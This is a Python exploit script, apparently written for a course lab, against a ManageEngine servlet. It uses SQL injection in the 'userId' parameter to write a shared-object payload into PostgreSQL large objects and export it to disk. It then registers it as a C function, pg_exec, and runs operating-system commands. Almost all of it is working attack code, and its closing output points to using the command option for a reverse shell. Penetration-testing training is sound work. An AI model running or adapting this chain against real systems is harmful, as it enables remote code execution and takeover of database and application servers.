#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Full SQLi -> PostgreSQL large object -> shared-object UDF -> command execution.

Flow (same steps as the chapter, adapted from Windows DLL to Linux .so):

  1. lo_unlink(1337)                       xoa large object cu
  2. lo_import('/etc/hostname', 1337)      tao large object metadata
  3. UPDATE/INSERT PG_LARGEOBJECT ...      ghi tung page 2048 byte = 4096 hex
  4. lo_export(1337, '/tmp/pg_exec.so')    ghi shared object ra dia
  5. CREATE FUNCTION pg_exec(text) ...     load UDF
  6. SELECT pg_exec($$command$$)           chay lenh trong container web/DB

The uploaded payload is ManageEngine/linux/poc/payload/pg_exec.so, compiled against
the PostgreSQL 15 server headers for this Linux lab.
"""

import argparse
from pathlib import Path

import httpx


ENDPOINT = "/servlet/AMUserResourcesSyncServlet"
LOID = 1337
# PostgreSQL large-object pages are 2048 bytes in this image. A hex chunk is
# therefore 4096 characters; this matches the 4096-byte slices in the course
# script, which were hexlified first.
CHUNK_HEX = 4096


class Exploit:
    def __init__(self, target, payload_path, proxy=None):
        self.endpoint = target.rstrip("/") + ENDPOINT
        self.client = httpx.Client(verify=False, timeout=60, proxy=proxy)
        self.payload = Path(payload_path).read_bytes()
        self.payload_hex = self.payload.hex()

    def make_request(self, sql):
        payload = "1;%s;--" % sql
        response = self.client.get(
            self.endpoint, params={"ForMasRange": "1", "userId": payload}
        )
        print(f"[*] SQL ({len(payload)} chars): {sql[:100]}")
        print(f"    HTTP {response.status_code}; body={response.text[:80]!r}")

    def inject(self):
        print("[+] Deleting existing large object")
        self.make_request("SELECT lo_unlink(%d)" % LOID)

        print("[+] Creating large object for the UDF payload")
        # The content here is irrelevant; this creates pg_largeobject_metadata.
        self.make_request("SELECT lo_import($$/etc/hostname$$,%d)" % LOID)

        pages = 0
        for offset in range(0, len(self.payload_hex), CHUNK_HEX):
            chunk = self.payload_hex[offset:offset + CHUNK_HEX]
            page = pages
            if page == 0:
                sql = (
                    "UPDATE PG_LARGEOBJECT SET data=decode($$%s$$, $$hex$$) "
                    "where loid=%d and pageno=%d" % (chunk, LOID, page)
                )
            else:
                sql = (
                    "INSERT INTO PG_LARGEOBJECT (loid,pageno,data) "
                    "VALUES (%d,%d,decode($$%s$$, $$hex$$))"
                    % (LOID, page, chunk)
                )
            self.make_request(sql)
            pages += 1
        print(f"[+] Uploaded {len(self.payload)} bytes in {pages} large-object pages")

        print("[+] Exporting shared library to the database filesystem")
        self.make_request("SELECT lo_export(%d,$$/tmp/pg_exec.so$$)" % LOID)

        print("[+] Creating pg_exec(text) UDF")
        self.make_request(
            "CREATE OR REPLACE FUNCTION pg_exec(text) RETURNS integer "
            "AS $$/tmp/pg_exec.so$$,$$pg_exec$$ LANGUAGE C STRICT"
        )

    def trigger(self, command):
        for char in "&<>\"'":
            if char in command:
                raise ValueError(
                    "command must not contain HTML-special %r: userId is "
                    "HTML-encoded before reaching the DB. Use a pipe such as "
                    "'id | tee /tmp/file' instead of '>' redirection." % char
                )
        if "$$" in command:
            raise ValueError("command must not contain $$ in this simple PoC")
        print(f"[+] Triggering command: {command}")
        self.make_request("SELECT pg_exec($$%s$$)" % command)

    def close(self):
        self.client.close()


def main():
    parser = argparse.ArgumentParser(
        description="ManageEngine SQLi to RCE via PostgreSQL large objects"
    )
    parser.add_argument("-t", "--target", default="https://127.0.0.1:8443")
    parser.add_argument(
        "--payload",
        default=str(Path(__file__).resolve().parent / "payload" / "pg_exec.so"),
    )
    parser.add_argument(
        "--command", default="id | tee /tmp/me_rce_proof.txt",
        help="Command executed by pg_exec() inside the db container",
    )
    parser.add_argument("--proxy")
    args = parser.parse_args()

    exploit = Exploit(args.target, args.payload, args.proxy)
    try:
        exploit.inject()
        exploit.trigger(args.command)
    finally:
        exploit.close()

    print()
    print("[+] Chain finished.")
    print("[i] Verify on the lab host:")
    print("    docker exec oswe-manageengine cat /tmp/me_rce_proof.txt")
    print("[i] For a reverse shell, set --command to a listener/callback command.")


if __name__ == "__main__":
    main()
